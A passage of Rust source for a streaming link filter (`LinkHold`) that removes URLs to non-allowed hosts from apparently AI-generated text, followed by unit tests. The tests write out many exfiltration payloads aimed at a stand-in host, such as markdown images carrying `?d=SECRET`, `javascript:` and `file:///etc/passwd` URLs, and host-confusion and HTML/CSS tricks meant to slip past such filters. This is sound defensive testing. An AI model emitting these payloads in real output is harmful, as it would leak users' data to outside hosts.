/// how a URL is judged depends on all of it. So text is released only up to
/// the last word break before anything still open (an HTML tag without its
/// `>`, a markdown `[label]` or `[label](url` without its `)`, a reference
/// definition without its destination, CSS or a `(` waiting for its URL) and
/// judged as [`strip`] would judge it in the whole text. In modes `all` and
/// `off` that is exact. In `images` mode whether a link stays can depend on a
/// label sent earlier, and the stream then removes it: it may remove more
/// than the whole text, never less (the `links_stream` fuzz target checks
/// both). Prose streams a word behind. A construct left
/// open past [`HOLD_MAX`] bytes is released up to its last word break all the
/// same, with any URL in a tag still open there removed whatever its host.
///
/// [`cut`](LinkHold::cut) releases everything when a block of text ends before
/// the stream does (the reply begins after the reasoning, a tool call goes
/// out). A word cut off there is remembered, and what continues it is judged
/// together with it, as a client that joins the two would read them.
#[derive(Debug, Clone)]
pub struct LinkHold {
    policy: LinkPolicy,
    held: String,
    scan: Scan,
    /// Where the text released so far leaves an HTML reader.
    tag: Tag,
    /// The text released so far ends inside a `<style>` element.
    style: bool,
    /// The text released so far ends inside a markdown destination or
    /// reference definition (a release forced by [`HOLD_MAX`], or a cut).
    dest: bool,
    /// The word a cut ended in the middle of, as it was sent.
    glue: String,
    /// The same as far back as a bare link can go (to the last ASCII space or
    /// `<`) or a markdown destination (to a space, with the `](` or `]:`).
    run: String,
    /// That one was opened before `run`.
    run_dest: bool,
    /// The last characters read before a cut, enough to know a `<style` that
    /// goes on after it.
    tail: String,
    /// The last character sent before a cut.
    prev: char,
    /// The last one that browsers do not drop before an address.
    opener: char,
    removed: usize,
}

impl LinkHold {
    pub fn new(policy: LinkPolicy) -> Self {
        Self {
            policy,
            held: String::new(),
            scan: Scan::default(),
            tag: Tag::default(),
            style: false,
            dest: false,
            glue: String::new(),
            run: String::new(),
            run_dest: false,
            tail: String::new(),
            prev: char::default(),
            opener: char::default(),
            removed: 0,
        }
    }

    /// URLs removed so far.
    pub fn removed(&self) -> usize {
        self.removed
    }

    /// Add text; returns what can be sent now.
    pub fn push(&mut self, text: &str) -> String {
        if self.policy.all {
            return text.to_string();
        }
        self.held.push_str(text);
        self.scan.read(&self.held);
        let mut out = String::new();
        if let Some(n) = self.scan.safe_cut() {
            // A break read while nothing was open.
            out.push_str(&self.release(n, false, false));
        }
        if self.held.len() > HOLD_MAX {
            if let Some((n, dest)) = self.scan.last_break {
                out.push_str(&self.release(n, true, dest));
            }
        }
        out
    }

    /// The text breaks off here though more may follow later: release
    /// everything held.
    pub fn cut(&mut self) -> String {
        let dest = self.scan.dest_open();
        self.release(self.held.len(), true, dest)
    }

    /// The text is complete: release everything held.
    pub fn finish(&mut self) -> String {
        let dest = self.scan.dest_open();
        let out = self.release(self.held.len(), false, dest);
        self.glue.clear();
        self.run.clear();
        out
    }

    /// Send the first `n` bytes held. `dest`: a markdown destination or
    /// reference definition is open at `n`, as the scan read it there.
    fn release(&mut self, n: usize, open_end: bool, dest: bool) -> String {
        if n == 0 {
            return String::new();
        }
        let raw: String = self.held.drain(..n).collect();
        let mut piece = Text::read(&raw, self.tag);
        let after = piece.end;
        let seam: String = self.tail.chars().chain(raw.chars().take(5)).collect();
        self.style |= seam.to_ascii_lowercase().contains("<style");
        let style = style_open(&piece, raw.len(), self.style);
        // A word cut off before goes on here: judge the two halves together.
        let glue = std::mem::take(&mut self.glue);
        let mut extra = 0;
        if !glue.is_empty() {
            let lead = raw.find(breaks_word).unwrap_or(raw.len());
            if lead > 0 {
                // In a tag, nothing that joins into a URL may stay.
                let policy = if self.tag.is_open() {
                    LinkPolicy::default()
                } else {
                    self.policy.clone()
                };
                let ctx = Ctx {
                    tag: self.tag,
                    style: self.style,
                    dest: self.dest,
                    open_end: self.tag.is_open(),
                    ..Ctx::default()
                };
                // If stripping the two together touches this half, a URL runs
                // into it (counting removals is not enough: the first half can
                // lose a URL of its own while another forms across the cut).
                let joined = format!("{glue}{}", &raw[..lead]);
                if !strip_in(&joined, &policy, ctx).text.ends_with(&raw[..lead]) {
                    let mut out = Rewrite::new(&piece);
                    out.replace(0, lead, REMOVED);
                    piece = out.finish();
                    extra = 1;
                }
            }
        }
        // An allowed host at the end of the first half can go on past a
        // character that ends a URL here (`'@host`): the first half would then
        // not have been sent as it was. In a tag it was not, but a markdown
        // destination there can have been, as long as it was one word.
        let run = std::mem::take(&mut self.run);
        let inner = DEST_OPENERS.iter().filter_map(|t| run.find(t)).min();
        let in_dest = !run.is_empty() && self.run_dest || inner.is_some();
        let on = raw
            .find(|c: char| c.is_ascii_whitespace() || c == '<' && !in_dest)
            .unwrap_or(raw.len());
        if extra > 0 {
            piece = piece.or_as_written(self.tag);
        }
        if extra == 0 && on > 0 && !run.is_empty() {
            // The word as a whole, and the destination that opens inside it.
            let goes_on = [Some(0), inner.filter(|i| *i > 0)];
            let leads_on = goes_on.into_iter().flatten().any(|from| {
                let ctx = Ctx {
                    style: self.style,
                    dest: from == 0 && self.run_dest,
                    ..Ctx::default()
                };
                let sent = &run[from..];
                let stays = |s: &str| strip_in(s, &self.policy, ctx).text.starts_with(sent);
                stays(sent) && !stays(&format!("{sent}{}", &raw[..on]))
            });
            if leads_on {
                let mut out = Rewrite::new(&piece);
                out.replace(0, on, REMOVED);
                piece = out.finish().or_as_written(self.tag);
                extra = 1;
            }
        }
        let s = strip_text(
            piece,
            &self.policy,
            Ctx {
                tag: self.tag,
                style: self.style,
                dest: self.dest,
                prev: self.prev,
                opener: self.opener,
                open_end,
            },
        );
        self.removed += s.removed + extra;
        // Half a word can have been taken out that alone does not look like a
        // URL (the `v` of `vbscript:`), and what is left in its place ends a
        // tag's name: go on with what was written and with what was sent.
        let start = std::mem::replace(&mut self.tag, after);
        if s.removed + extra > 0 && (start.is_open() || after.is_open()) {
            self.tag = after.or(Text::read(&s.text, start).end);
        }
        self.style = style;
        self.tail.push_str(&raw);
        let last = self.tail.char_indices().rev().nth(4);
        self.tail.drain(..last.map_or(0, |(i, _)| i));
        let before = self.prev;
        self.prev = s.text.chars().next_back().unwrap_or(before);
        let opener = s.text.chars().rev().find(|c| starts_word(*c));
        self.opener = opener.unwrap_or(self.opener);
        let was_dest = self.dest;
        // A destination this piece leaves open; one opened before stays open
        // across whitespace and for as long as its first word goes on.
        let word = raw.trim_start_matches(WS);
        let word = word.strip_prefix('<').unwrap_or(word);
        self.dest = dest || (self.dest && !word.contains(breaks_word));
        if self.held.is_empty() || self.tag != after {
            let opener = self.scan.opener;
            self.scan = Scan::new(self.tag);
            if self.held.is_empty() {
                self.scan.opener = opener;
            }
            // A label the cut ended with: `(` or `:` may come next.
            self.scan.closed = (self.prev == ']').then_some(0);
            // Or a quote or bracket, whose address may come next.
            let opened = !self.tag.is_open() && opens_address(self.opener);
            self.scan.lead = opened.then_some((0, false));
            self.scan.read(&self.held);
        } else {
            self.scan.shift(n);
        }
        if open_end {
            // What the piece ends with, and all before it if nothing ends it.
            let after = |ends: fn(char) -> bool| {
                let mut back = s.text.char_indices().rev();
                back.find(|(_, c)| ends(*c)).map(|(i, c)| i + c.len_utf8())
            };
            if !raw.ends_with(breaks_word) {
                self.glue = match after(breaks_word) {
                    Some(at) => s.text[at..].to_string(),
                    None if extra == 0 => glue + &s.text,
                    None => s.text.clone(),
                };
            }
            // The last word, and what is before it.
            let at = after(|c| c.is_ascii_whitespace()).unwrap_or(0);
            let (lead, word) = s.text.split_at(at);
            let lead = lead.trim_end_matches(WS);
            if at == 0 && extra == 0 && (in_dest || run.is_empty() && was_dest) {
                self.run_dest = run.is_empty() || self.run_dest;
                self.run = run + &s.text;
            } else if DEST_OPENERS.iter().any(|t| lead.ends_with(t)) {
                self.run = s.text[lead.len() - 2..].to_string();
                self.run_dest = false;
            } else if lead.is_empty() && was_dest && at > 0 {
                (self.run, self.run_dest) = (word.to_string(), true);
            } else if before == ']'
                && s.text.starts_with(['(', ':'])
                && (at == 0 || lead.len() == 1)
            {
                // The label ended the piece before this one, and may be in a
                // bare link that goes on.
                let goes_on = at == 0 && extra == 0 && run.ends_with(']');
                let label = if goes_on { &run } else { "]" };
                (self.run, self.run_dest) = (format!("{label}{}", s.text), false);
            } else {
                // In no destination: a bare link ends at a `<` too, but not a
                // destination that opens before it. Neither ends at the other:
                // `https://docs.example.com](a'@host` is one link to `host`.
                let opener = DEST_OPENERS.iter().filter_map(|t| word.find(t)).min();
                let opener = opener.map_or(s.text.len(), |i| at + i);
                self.run = match after(ends_run) {
                    Some(start) => s.text[start.min(opener)..].to_string(),
                    None if extra == 0 => run + &s.text,
                    None => s.text.clone(),
                };
                self.run_dest = false;
            }
        }
        s.text
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pol(e: &[&str]) -> LinkPolicy {
        LinkPolicy::new(e)
    }

    fn gone(text: &str, policy: &LinkPolicy) -> bool {
        let s = strip(text, policy);
        s.removed > 0 && !s.text.contains("evil")
    }

    #[test]
    fn markdown_images_and_links_to_other_hosts_are_removed() {
        let p = pol(&["docs.example.com"]);
        let s = strip(
            "Here: ![chart](https://evil.test/p.png?d=SECRET) and [click](https://evil.test/x).",
            &p,
        );
        assert_eq!(s.text, "Here: [image removed] and click [link removed].");
        assert_eq!(s.removed, 2);
        assert!(!s.text.contains("SECRET"));
    }

    /// Found by the `links_stream` fuzz target: `\b` does not match between
    /// `_` and a letter, so `_https://evil.test/x_` (an emphasised autolink in
    /// GFM) was left in place, and so is a URL a renderer starts mid-word.
    #[test]
    fn a_url_that_starts_after_an_underscore_or_inside_a_word_is_found() {
        let p = pol(&["docs.example.com"]);
        let s = strip("see _https://evil.test/x?d=SECRET_ now", &p);
        assert_eq!(s.text, "see _[link removed] now");
        for t in [
            "_www.evil.test/p_",
            "x_https://evil.test/x",
            "xhttps://evil.test/x",
            "awww.evil.test/x",
            "xftp://evil.test/x",
            "_HTTPS:\\\\evil.test/x",
        ] {
            assert!(gone(t, &p), "{t:?} -> {:?}", strip(t, &p).text);
        }
        // Allowed hosts stay wherever the URL starts.
        let ok = "_https://docs.example.com/a_ and xhttps://docs.example.com/b";
        assert_eq!(strip(ok, &p).text, ok);
        // Words that only end in a scheme's letters are not URLs.
        for t in ["metadata:x", "profile:admin", "flows:3", "chttp:x"] {
            assert_eq!(strip(t, &p).text, t, "{t:?}");
        }
    }

    /// Found by the `links_stream` fuzz target, and widened in review: a URL
    /// read with an allowed host to the next stop carried a `https://` inside
    /// it, which renderers can link on its own (`https:/host/(https://...`,
    /// or `xhttps://host/(https://...`, where GFM links only the inner one).
    #[test]
    fn a_url_inside_another_is_judged_on_its_own() {
        let p = pol(&["docs.example.com"]);
        let s = strip(
            "see https:/docs.example.com/x(https://evil.test/p?d=SECRET) ok",
            &p,
        );
        assert_eq!(s.text, "see https:/docs.example.com/x([link removed]) ok");
        assert_eq!(s.removed, 1);
        for t in [
            "https:docs.example.com/https://evil.test/p",
            "https:\\\\docs.example.com/https://evil.test/p",
            "xhttps://docs.example.com/(https://evil.test/p?d=SECRET",
            "_https://docs.example.com/(https://evil.test/p",
            "https://docs.example.com/r?u=https://evil.test/x",
            "https://docs.example.com/r?u=HTTPS:\\\\evil.test/x",
        ] {
            assert!(gone(t, &p), "{t:?} -> {:?}", strip(t, &p).text);
        }
        // The outer URL keeps its allowed part; an inner allowed URL stays.
        assert_eq!(
            strip("https://docs.example.com/r?u=https://evil.test/x", &p).text,
            "https://docs.example.com/r?u=[link removed]"
        );
        let both = "https://docs.example.com/r?u=https://docs.example.com/x";
        assert_eq!(strip(both, &p).text, both);
        // An inner URL that starts where the outer one's host
        // or port seems to be is judged on its own too.
        for t in [
            "xhttps://docs.example.com:(https://evil.test/x",
            "xhttps://docs.example.com:abc(https://evil.test/x",
            "xhttps://docs.example.com@(https://evil.test/x",
            "xhttps://a@docs.example.com:(https://evil.test/x",
            "xhttps://docs.example.com(https://evil.test/x",
            "https:/docs.example.com:(https://evil.test/x",
            "xhttps:\\\\docs.example.com:(https:\\\\evil.test/x",
            "xhttps://docs.example.com:(HTTP:\\\\evil.test/x",
        ] {
            assert!(gone(t, &p), "{t:?} -> {:?}", strip(t, &p).text);
        }
        // An `https:` inside the host is part of the host.
        assert!(gone(
            "<img src=\"https://docs.example.comhttps://\n.x/p.png\">",
            &p
        ));
        assert!(gone("https://docs.example.comhttps://evil.test/x", &p));
        // A match that ends at an inner scheme, or one slash into it, is read
        // without running off its end (4e38aa2 panicked here).
        for t in [
            "https:/x.test/https:",
            "https:/x.test/http:/",
            "https:x/HTTPS:\\",
        ] {
            strip(t, &p);
        }
    }

    /// Each nested URL used to start a new search
    /// that ran to the end of the run, so many URLs back to back cost time
    /// quadratic in their number, whole and streamed.
    #[test]
    fn many_urls_back_to_back_are_stripped_in_linear_time() {
        let p = pol(&["docs.example.com"]);
        let n = 20_000;
        let text = "https://evil.test/".repeat(n);
        let t = std::time::Instant::now();
        let s = strip(&text, &p);
        let whole = t.elapsed();
        assert_eq!(s.removed, n);
        assert_eq!(s.text, REMOVED.repeat(n));
        let t = std::time::Instant::now();
        let mut h = LinkHold::new(p.clone());
        let mut out = String::new();
        for piece in text.as_bytes().chunks(7) {
            out.push_str(&h.push(std::str::from_utf8(piece).unwrap_or_default()));
        }
        out.push_str(&h.finish());
        let streamed = t.elapsed();
        assert_eq!(out, s.text);
        eprintln!("{n} URLs: whole {whole:?}, streamed {streamed:?}");
        // Generous for an unoptimised test build; quadratic took far longer.
        assert!(
            whole.as_secs() < 10 && streamed.as_secs() < 10,
            "{whole:?} {streamed:?}"
        );
    }

    #[test]
    fn allowed_hosts_are_left_byte_for_byte() {
        let p = pol(&["docs.example.com", "*.cdn.example.com"]);
        let text = "See [guide](https://docs.example.com/a?b=1) and ![x](https://img.cdn.example.com/x.png) (https://DOCS.example.com./y).";
        let s = strip(text, &p);
        assert_eq!(s.text, text);
        assert_eq!(s.removed, 0);
    }

    #[test]
    fn nothing_is_allowed_without_an_allow_list_and_star_allows_everything() {
        let text = "![](https://a.test/x.png) www.b.test/page";
        assert_eq!(strip(text, &pol(&[])).removed, 2);
        let off = strip(text, &pol(&["*"]));
        assert_eq!((off.text.as_str(), off.removed), (text, 0));
    }

    #[test]
    fn wildcard_entries_cover_subdomains_but_not_the_bare_domain() {
        let p = pol(&["*.example.com"]);
        assert_eq!(strip("https://a.example.com/x", &p).removed, 0);
        assert_eq!(strip("https://example.com/x", &p).removed, 1);
        assert_eq!(strip("https://example.com.evil.test/x", &p).removed, 1);
        assert_eq!(strip("https://notexample.com/x", &p).removed, 1);
    }

    #[test]
    fn html_tags_and_attributes() {
        let p = pol(&["docs.example.com"]);
        for t in [
            r#"<img src="https://evil.test/a.png">"#,
            r#"<img srcset="https://docs.example.com/a.png 1x, https://evil.test/b.png 2x">"#,
            r#"<a href='https://evil.test/'>x</a>"#,
            r#"<iframe src=https://evil.test/f></iframe>"#,
            r#"<div style="background:url(https://evil.test/b.png)"></div>"#,
            r#"<meta http-equiv="refresh" content="0;url=https://evil.test/">"#,
            r#"<img src="//evil.test/a.png">"#,
        ] {
            assert!(gone(t, &p), "{t} -> {:?}", strip(t, &p).text);
        }
    }

    #[test]
    fn bare_urls_autolinks_and_www() {
        let p = pol(&[]);
        for t in [
            "see https://evil.test/x",
            "<https://evil.test/x>",
            "HTTPS://EVIL.TEST/x",
            "go to www.evil.test/x now",
            "https:evil.test/x",
        ] {
            assert!(gone(t, &p), "{t}");
        }
    }

    /// Found by the fuzzer: what looks like closing punctuation is part of the
    /// host, and a browser drops the control character behind it.
    #[test]
    fn control_characters_do_not_hide_where_a_bare_link_goes_on_to() {
        let p = pol(&["docs.example.com"]);
        for end in ["", "\u{2}", "\u{2}\u{5}", ".\u{1f}", "\u{2})"] {
            let t = format!("see https://docs.example.com).evil.test{end} now");
            let s = strip(&t, &p);
            assert_eq!(s.removed, 1, "{t:?}");
            assert!(!s.text.contains("https:"), "{:?}", s.text);
        }
        let t = "(see https://docs.example.com).\u{2} now";
        assert_eq!(strip(t, &p).text, t);
    }

    #[test]
    fn reference_style_definitions_lose_their_url() {
        let p = pol(&[]);
        let s = strip("![alt][r]\n\n[r]: https://evil.test/p.png?d=SECRET", &p);
        assert!(
            !s.text.contains("evil") && !s.text.contains("SECRET"),
            "{}",
            s.text
        );
    }

    #[test]
    fn browser_style_host_tricks_do_not_pass_as_the_allowed_host() {
        let p = pol(&["docs.example.com"]);
        for t in [
            "https://docs.example.com@evil.test/x",
            "https://docs.example.com:pw@evil.test/x",
            r"https://evil.test\@docs.example.com/x",
            "https://evil.test#@docs.example.com/x",
            "https://evil.test?x=docs.example.com",
            "https://docs.example.com.evil.test/x",
            "https://%65vil.test/x",
            "https:\\\\evil.test/x",
            "https://evil.test./x",
        ] {
            assert!(gone(t, &p), "{t} -> {:?}", strip(t, &p).text);
        }
        // A port or a trailing dot on the allowed host is still that host.
        assert_eq!(strip("https://docs.example.com:8443/x", &p).removed, 0);
        assert_eq!(strip("https://docs.example.com./x", &p).removed, 0);
    }

    #[test]
    fn line_breaks_inside_an_html_tag_cannot_extend_an_allowed_host() {
        let p = pol(&["docs.example.com"]);
        let t = "<img src=\"https://docs.example.com\n.evil.test/x.png\">";
        let s = strip(t, &p);
        assert_eq!(s.removed, 1, "{}", s.text);
        // The same break in running text is just a line break.
        assert_eq!(strip("https://docs.example.com\nNext line", &p).removed, 0);
    }

    #[test]
    fn character_references_cannot_hide_a_url() {
        let p = pol(&["docs.example.com"]);
        for t in [
            "<img src=\"https&#58;//evil.test/a.png\">",
            "<img src=\"&#104;ttps://evil.test/a.png\">",
            "<img src=\"https&colon;&sol;&sol;evil.test/a.png\">",
            "![x](&#x68;ttps://evil.test/a.png)",
        ] {
            assert!(gone(t, &p), "{t} -> {:?}", strip(t, &p).text);
        }
        // Harmless references are left alone.
        let ok = "Tom &amp; Jerry &lt;3";
        assert_eq!(strip(ok, &p).text, ok);
    }

    #[test]
    fn dangerous_schemes_never_survive_and_mailto_is_checked_by_domain() {
        let p = pol(&["example.com"]);
        for t in [
            "[x](javascript:alert(1))",
            "![x](data:image/svg+xml;base64,AAAA)",
            "file:///etc/passwd",
            "wss://evil.test/s",
        ] {
            assert!(strip(t, &p).removed > 0, "{t}");
        }
        assert_eq!(strip("mailto:me@example.com", &p).removed, 0);
        assert_eq!(strip("mailto:me@evil.test?body=SECRET", &p).removed, 1);
        assert_eq!(strip("mailto:me@example.com,x@evil.test", &p).removed, 1);
    }

    #[test]
    fn code_is_not_exempt_but_comments_and_relative_links_are_left_alone() {
        let p = pol(&[]);
        assert!(gone("```\ncurl https://evil.test/x\n```", &p));
        assert!(gone("`https://evil.test/x`", &p));
        for ok in [
            "// TODO: fix this",
            "[top](#top) and ![](images/a.png) and [x](/docs/a)",
            "a//b and c/d",
        ] {
            assert_eq!(strip(ok, &p).text, ok, "{ok}");
        }
    }

    fn images(e: &[&str]) -> LinkPolicy {
        LinkPolicy::new(e).with_mode(LinkMode::Images)
    }

    #[test]
    fn images_mode_keeps_links_a_reader_has_to_click() {
        let p = images(&[]);
        for t in [
            "see https://evil.test/x",
            "go to www.evil.test/x now",
            "[docs](https://evil.test/x)",
            "[read the docs](<https://evil.test/x>)",
            "<https://evil.test/x>",
            "(see https://evil.test/x)",
            "write to mailto:me@evil.test",
        ] {
            assert_eq!(strip(t, &p).text, t, "{t}");
        }
    }

    #[test]
    fn images_mode_still_removes_what_a_client_fetches_by_itself() {
        let p = images(&["docs.example.com"]);
        for t in [
            "![x](https://evil.test/p.png?d=SECRET)",
            "![a chart](<https://evil.test/p.png>)",
            "![x](\nhttps://evil.test/p.png)",
            "![x][r]\n\n[r]: https://evil.test/p.png",
            "[r]:\n  https://evil.test/p.png",
            "<img src=\"https://evil.test/p.png\">",
            "<img alt=\"a>b\" src=\"https://evil.test/p.png\">",
            "<a href=\"https://evil.test/x\">x</a>",
            "<div style=\"background:url(https://evil.test/b.png)\"></div>",
            "<style>body{background:url(https://evil.test/b.png)}</style>",
            "<style>@import \"https://evil.test/x.css\";</style>",
            "<style>a{background:image-set(\"https://evil.test/b.png\" 1x)}</style>",
            "[x](https&#58;//evil.test/a)",
            "[x](javascript:alert(1))",
            "x](https://evil.test/p.png)",
            "<img src=\"//evil.test/a.png\">",
        ] {
            let s = strip(t, &p);
            assert!(s.removed > 0, "{t} -> {:?}", s.text);
        }
        // The one URL after a style element closes is a link again.
        let s = strip(
            "<style>a{b:url(https://evil.test/b.png)}</style> https://evil.test/x",
            &p,
        );
        assert_eq!(s.removed, 1, "{}", s.text);
        assert!(s.text.ends_with("https://evil.test/x"), "{}", s.text);
        // Images from an allowed host stay.
        let ok = "![x](https://docs.example.com/p.png)";
        assert_eq!(strip(ok, &p).text, ok);
        // A link around an image: the image goes, the link stays.
        let s = strip(
            "[![logo](https://evil.test/l.png)](https://evil.test/x)",
            &p,
        );
        assert_eq!(s.text, "[[image removed]](https://evil.test/x)");
        assert_eq!(s.removed, 1);
    }

    #[test]
    fn images_mode_is_not_fooled_by_what_markdown_reads_before_brackets() {
        // A `[` inside a code span, an autolink or HTML is not where the label
        // starts: markdown sees the `![` before it, so these are images.
        let p = images(&[]);
        for t in [
            "![`[`](https://evil.test/p.png)",
            "![<http://x[y>](https://evil.test/p.png)",
            "![<b title=\"[\">](https://evil.test/p.png)",
        ] {
            let s = strip(t, &p);
            assert_eq!(s.removed, 1, "{t} -> {}", s.text);
        }
        // The price: a link whose label holds code is judged as an image too.
        assert_eq!(strip("[`x`](https://evil.test/x)", &p).removed, 1);
        assert_eq!(strip("[x](https://evil.test/x)", &p).removed, 0);
    }

    #[test]
    fn a_destination_may_start_after_spaces() {
        for p in [pol(&["docs.example.com"]), images(&["docs.example.com"])] {
            for t in [
                "![a](  //evil.test/p.png)",
                "![a](\n//evil.test/p.png)",
                "<img src= //evil.test/p.png>",
                "![x][r]\n\n[r]: //evil.test/p.png",
            ] {
                let s = strip(t, &p);
                assert_eq!(s.removed, 1, "{t} -> {}", s.text);
            }
        }
    }

    #[test]
    fn a_destination_cut_open_keeps_its_url_judged_as_an_image() {
        let p = images(&["docs.example.com"]);
        let spaces = " ".repeat(HOLD_MAX + 100);
        // Held past the limit inside the whitespace before a destination.
        for url in ["https://evil.test/p.png", "//evil.test/p.png"] {
            for open in ["![a](", "[r]:"] {
                let mut h = LinkHold::new(p.clone());
                let mut out = h.push(open);
                for c in spaces.chars() {
                    out.push_str(&h.push(&c.to_string()));
                }
                out.push_str(&h.push(&format!("{url}) and on")));
                out.push_str(&h.finish());
                assert!(!out.contains("evil.test"), "{open}...{url}: {out}");
                // All of it in one piece: the destination closes before the
                // limit forces the release, so the state at the cut counts.
                let mut h = LinkHold::new(p.clone());
                let mut out = h.push(&format!("{open}{spaces}{url}) and on"));
                out.push_str(&h.finish());
                assert!(!out.contains("evil.test"), "{open}...{url} at once: {out}");
            }
        }
        // A label long enough to force the release, which falls just after
        // `](` and a space; the URL comes in the next piece.
        let mut h = LinkHold::new(p.clone());
        let mut out = h.push(&format!("![{}]( ", "a".repeat(1100)));
        out.push_str(&h.push("https://evil.test/p.png?d=SECRET) "));
        out.push_str(&h.finish());
        assert!(!out.contains("evil.test"), "{out}");
        assert_eq!(h.removed(), 1);
        // A block that ends after `](` and a space; the URL comes after.
        let mut h = LinkHold::new(p.clone());
        let first = h.push("look ![a]( ") + &h.cut();
        let second = h.push("https://evil.test/p.png) and on") + &h.finish();
        assert!(
            !format!("{first}{second}").contains("evil.test"),
            "{first}{second}"
        );
        // ...and one that ends in the middle of the scheme.
        let mut h = LinkHold::new(p.clone());
        let first = h.push("look ![a]( htt") + &h.cut();
        let second = h.push("ps://evil.test/p.png) and on") + &h.finish();
        assert!(
            !format!("{first}{second}").contains("evil.test"),
            "{first}{second}"
        );
        // Its label out of sight, a link cut open there is judged as an image
        // too: the safe side.
        let mut h = LinkHold::new(p);
        let first = h.push("look [a]( ") + &h.cut();
        let second = h.push("https://evil.test/x) and on") + &h.finish();
        assert_eq!(
            format!("{first}{second}"),
            "look [a]( [link removed]) and on"
        );
    }

    #[test]
    fn off_mode_removes_nothing() {
        let p = LinkPolicy::new(&["docs.example.com"]).with_mode(LinkMode::Off);
        assert!(p.is_off());
        let t = "![x](https://evil.test/p.png) [y](javascript:alert(1))";
        assert_eq!(strip(t, &p).text, t);
        assert!(!pol(&["docs.example.com"]).is_off());
        assert!(!images(&[]).is_off());
    }

    #[test]
    fn a_quoted_angle_bracket_does_not_end_a_tag() {
        let p = pol(&["docs.example.com"]);
        for t in [
            "<img alt=\"a>b\" src=\"https://docs.example.com\n.evil.test/x.png\">",
            "<img alt='a>b' src=https://docs.example.com\n.evil.test/x.png>",
        ] {
            let s = strip(t, &p);
            assert_eq!(s.removed, 1, "{t} -> {}", s.text);
        }
        // `<` followed by a space opens no tag, so a line break there is just
        // a line break.
        assert_eq!(strip("a < b https://docs.example.com\nNext", &p).removed, 0);
    }

    #[test]
    fn images_mode_reads_tags_as_a_browser_reads_what_is_sent() {
        let p = images(&["docs.example.com"]);
        // Each of these hides a tag, a style element or a markdown image from
        // a filter that reads the text before it in one way only. A URL that
        // stays is one no client fetches: it sits in plain text.
        for (t, sent) in [
            // Found by the links_stream fuzz target: `<https:` opens a tag
            // until the URL is removed.
            (
                "<='https:/<https://t/'>x</a> <Ofram= e]s<a ://href='http</a> <//evil.test/f></iframe>",
                "<='https:/<[link removed]'>x</a> <Ofram= e]s<a ://href='http</a> <[link removed]></iframe>",
            ),
            (
                "<https://t/'><img alt='>' src=https://evil.test/p.png>",
                "<[link removed]'><img alt='>' src=[link removed]>",
            ),
            // A quote that opens no value, and one in a comment.
            (
                "<b '><img alt='>' src=https://evil.test/p.png>",
                "<b '><img alt='>' src=[link removed]>",
            ),
            (
                "<b =\"x=\"> \" src=https://evil.test/p.png>",
                "<b =\"x=\"> \" src=[link removed]>",
            ),
            (
                "<!-- it's --><img alt='>' src=https://evil.test/p.png>",
                "<!-- it's --><img alt='>' src=[link removed]>",
            ),
            // A quote after a URL that ends in `=` opens a value only until
            // the URL is removed.
            (
                "<img https://t/?a=\"b x=\"> \" src=https://evil.test/p.png>",
                "<img [link removed]\"b x=\"> \" src=[link removed]>",
            ),
            // Tidying up around a removed URL: what is left of the label must
            // not open a tag, lose a quote, or become an image's label.
            (
                "<[img alt=](data:x) src=https://evil.test/p.png>",
                "<[img alt=]([link removed]) src=https://evil.test/p.png>",
            ),
            (
                "<img x=\"![a\"](data:x)> \" src=https://evil.test/p.png>",
                "<img x=\"![a\"]([link removed])> \" src=https://evil.test/p.png>",
            ),
            (
                "!![a](data:x)(https://evil.test/p.png)",
                "!![a]([link removed])(https://evil.test/p.png)",
            ),
            (
                "[](data:x): https://evil.test/p.png\n\n!data:y",
                "[]([link removed]): https://evil.test/p.png\n\n![link removed]",
            ),
            // `</style` that does not close the element.
            (
                "<style></stylex>@import/**/\"https://evil.test/p.css\";</style>",
                "<style></stylex>@import/**/\"[link removed]\";</style>",
            ),
            (
                "<style><a title=\"</style>\"></a>@import/**/\"https://evil.test/p.css\";</style>",
                "<style><a title=\"</style>\"></a>@import/**/\"[link removed]\";</style>",
            ),
        ] {
            assert_eq!(strip(t, &p).text, sent, "{t}");
            streams_like_whole(t, &p);
        }
        // Quotes and apostrophes in ordinary HTML and prose hide nothing and
        // take no link with them.
        for t in [
            "<b>it's</b> at https://evil.test/x",
            "<a title=\"x > y\" id='z'>it's</a> [here](https://evil.test/x)",
            "<!-- don't --> see https://evil.test/x, or 'https://evil.test/y'",
            "Vec<String> isn't a tag: https://evil.test/x",
        ] {
            assert_eq!(strip(t, &p).text, t);
            streams_like_whole(t, &p);
        }
    }

    #[test]
    fn a_line_break_joins_a_host_wherever_a_browser_sees_a_tag() {
        // Mode `all`: the host is allowed, what a browser makes of it is not.
        let p = pol(&["docs.example.com"]);
        for before in ["<b '>", "<!-- it's -->", "<https://t/'>", "<b x='>' '>"] {
            let t = format!(
                "{before}<img alt='>' src=\"https://docs.example.com\n.evil.test/p.png?d=SECRET\">"
            );
            let s = strip(&t, &p).text;
            assert!(!s.contains("docs.example.com"), "{t} -> {s}");
            streams_like_whole(&t, &p);
        }
    }

    #[test]
    fn a_cut_does_not_hide_what_the_two_halves_make_together() {
        let p = images(&["docs.example.com"]);
        for (a, b) in [
            // An image's `!`, and its label.
            ("look !", "[a chart](https://evil.test/p.png)"),
            ("look ![a chart]", "( https://evil.test/p.png)"),
            // A reference definition.
            ("[r]", ": https://evil.test/p.png"),
            ("[r]", ": //evil.test/p.png"),
            // A `<` that opens a tag only with what comes after it, and one
            // that opens none.
            ("<", "img alt='>' src=https://evil.test/p.png>"),
            ("<", " '><img alt='>' src=https://evil.test/p.png>"),
            ("<", "https://t/'><img alt='>' src=https://evil.test/p.png>"),
            // An escaped bracket opens no label.
            ("![a \\", "[b](https://evil.test/p.png)"),
            // A style element.
            ("<sty", "le>@import/**/\"https://evil.test/p.css\";"),
            (
                "<style>a{}</style",
                "x>@import/**/\"https://evil.test/p.css\";",
            ),
        ] {
            let mut h = LinkHold::new(p.clone());
            let first = h.push(a) + &h.cut();
            let second = h.push(b) + &h.finish();
            let out = format!("{first}{second}");
            assert!(!out.contains("evil.test"), "{a:?} | {b:?} -> {out}");
        }
        // Cut again and again.
        let mut h = LinkHold::new(p.clone());
        let mut out = String::new();
        for piece in [
            "![a](", " <ht", "tps:", "//", "evil", ".test", "/p.png", ">)",
        ] {
            out.push_str(&h.push(piece));
            out.push_str(&h.cut());
        }
        assert!(!out.contains("https://evil"), "{out}");
        // A link after a cut stays a link.
        let mut h = LinkHold::new(p);
        let first = h.push("look at this: ") + &h.cut();
        let second = h.push("[a chart](https://evil.test/x)") + &h.finish();
        assert_eq!(
            format!("{first}{second}"),
            "look at this: [a chart](https://evil.test/x)"
        );
    }

    /// Markdown writes a backslash in a destination as `%5C`, which ends no
